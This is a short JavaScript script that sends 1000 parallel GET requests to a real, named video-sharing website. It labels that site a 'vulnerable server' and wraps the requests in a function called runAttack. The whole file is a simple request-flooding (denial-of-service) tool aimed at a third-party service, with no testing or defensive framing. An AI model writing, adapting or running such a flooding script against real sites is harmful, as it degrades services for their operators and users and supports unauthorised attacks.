

// Target URL of the vulnerable server
const TARGET_URL = "https://www.aparat.com/";

// Number of parallel requests
const REQUEST_COUNT = 1000;



async function sendRequest(id) {




    try {
        const response = await fetch(TARGET_URL, {
            method: "GET",
            headers: { "Content-Type": "application/json" },

        });

        const text = await response.text();

        console.log(`[${id}] Received response ${response.statusText} ${response.status} `);
    } catch (err) {
        console.error(`[${id}] Request failed: `, err.message);
    }
}

async function runAttack() {
    const promises = [];
    for (let i = 1; i <= REQUEST_COUNT; i++) {


        sendRequest(i);

    }
    // await Promise.all(promises);
}

runAttack();
